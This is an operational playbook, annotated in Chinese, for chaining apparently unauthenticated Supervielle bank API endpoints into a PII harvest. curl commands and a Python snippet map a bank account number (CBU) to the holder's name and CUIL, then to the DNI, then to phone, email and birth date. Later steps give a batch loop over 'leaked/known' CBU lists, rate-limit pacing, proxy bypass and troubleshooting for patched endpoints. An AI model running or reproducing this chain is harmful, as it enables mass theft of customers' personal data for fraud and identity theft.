# Supervielle 零鉴权双 oracle 拼装：CBU/alias → 姓名+CUIL → DNI → 手机+邮箱
# 环境：ARTEX 执行机 2026-11-14，curl --noproxy '*' / requests(trust_env=False) 直连
#      无 Cookie、无 Authorization，仅普通 Chrome UA，请求间隔 >= 2s
# 依赖：一个已知真实 CBU（22 位）或 bank alias
# 注意：HOST 用占位符；本文所有 DNI/CBU/姓名/邮箱均为脱敏示例，勿回灌真实客户 PII

OBE_HOST=<OBE_HOST>
OBI_HOST=<OBI_HOST>
CBU=<22位真实CBU或BANK_ALIAS>

## ── 第 1 步 oracle A：CBU/alias → 收款人姓名 + CUIL/CUIT（跨行、跨客户） ──
curl -sS --noproxy '*' -D - -H 'Accept: application/json' \
  "https://$OBE_HOST/obe/modulos/agenda/api/v1.0/destinatarios?identificador=$CBU"
# 200 示例（字段结构，值已脱敏）：
# {"destinatario":"<APELLIDO NOMBRE>",
#  "numeroDocumento":"20XXXXXXXX4",          <-- 自然人 11 位 CUIL
#  "cuentas":[{"cbu_cvu":"<22位>","alias":"<ALIAS>",
#              "nombre_banco":"<收款行>","tipoPersona":"F"}]}
# 判据：200 + destinatario + numeroDocumento + cuentas[].cbu_cvu
# 对照：不存在的键 -> 422 businessException；同模块其它端点 -> 401 No autenticado

## 同类端点（换模块前缀，语义一致）
# curl -sS --noproxy '*' -H 'Accept: application/json' \
#   "https://$OBE_HOST/obe/modulos/transferencias-inmediatas/api/v1.0/destinatarios?identificador=$CBU"
# 详见 kb id=1401

## ── 第 2 步 CUIL → DNI：自然人 CUIL 内嵌 8 位 DNI，无需破解 ──
python3 - <<'PY'
import sys
cuil = "20XXXXXXXX4"          # <- 用第 1 步的 numeroDocumento 替换
prefix, dni, chk = cuil[:2], cuil[2:10], cuil[10]
if prefix in ("20", "23", "24", "27"):
    print("natural person, DNI =", dni)
elif prefix in ("30", "33", "34"):
    print("legal person (CUIT) -> chain stops here")
else:
    print("unknown prefix", prefix)
# 可选校验位校验
w = [5,4,3,2,7,6,5,4,3,2]
s = sum(int(c)*k for c, k in zip(cuil[:10], w))
r = 11 - s % 11
print("check ok" if (0 if r == 11 else 9 if r == 10 else r) == int(chk) else "check mismatch")
PY

## ── 第 3 步 oracle B：DNI → 姓名 / 手机 / 邮箱 ──
DNI=XXXXXXXX
curl -sS --noproxy '*' -D - -H 'Accept: application/json' \
  -H 'X-Canal: obi' -H 'X-Aplicacion: fe-usuarios' -H "X-Usuario: $DNI" \
  "https://$OBI_HOST/obi/usuarios/api/personas/filtro?numero_documento=$DNI"
# 200 示例（脱敏）：
# {"id":<id_persona>,"numero_documento":"<DNI>","email":"<mailbox>@<domain>",
#  "telefono":"<手机>","nombre":"<NOMBRE>","apellido":"<APELLIDO>",
#  "genero":"M","fecha_nacimiento":"..."}
# 分支：200=有档案（才可能带 email/telefono） / 409=已注册无主体 / 404=无记录
# 实测 email 非空率约 15%（20 样本 3 条）

## ── 第 4 步 闭环校验（必做） ──
# 第1步 destinatario 与第3步 nombre+apellido 做归一化强匹配，
# 匹配才可认定「同一自然人」并拼接三件套：CBU(账号) + DNI + email

## ── 第 5 步 批量（只能从已知 CBU 列表出发） ──
# for cbu in $(cat known_cbus.txt); do
#   1) agenda  -> nombre_a, cuil
#   2) cuil    -> dni (前缀 20/23/24/27)
#   3) filtro  -> nombre_b, telefono, email
#   sleep 2
# done > triad.jsonl
#
# 阴性上限（不可盲枚举）：
#   10 家银行真实账户段 +1/+2 共 20 个 CBU -> 全 422，0 命中
#   25 个随机按校验位构造的合法 CBU        -> 0 命中
# 因此只能对「已泄露/已知的 CBU 列表」补齐，号段扫描无效

## ── 阴性/边界 ──
# - 链条只产出身份数据；agenda/filtro 的写操作与改密闸门均在 401 之后，无法升级
# - 企业 CUIT（前缀 30/33/34）不内嵌自然人 DNI，第 2 步终止
# - 409 分支说明 DNI 存在但取不到邮箱，可用作存在性 oracle，不能补三件套

## ── 常见失败原因 ──
# 1) 本机挂代理 -> 拿到代理页假 200/假 422：改用 --noproxy '*' 或 trust_env=False
# 2) 端点已打补丁 -> 邻居端点 401 作对照，确认模块是否还匿名
# 3) 版本前缀不同 -> 试 /api/v1/ 与 /api/v1.0/，或读该模块 swagger.json
# 4) 拿 CUIT 当 CUIL 取 [2:10] -> 得到错误 DNI，后续 filtro 全 404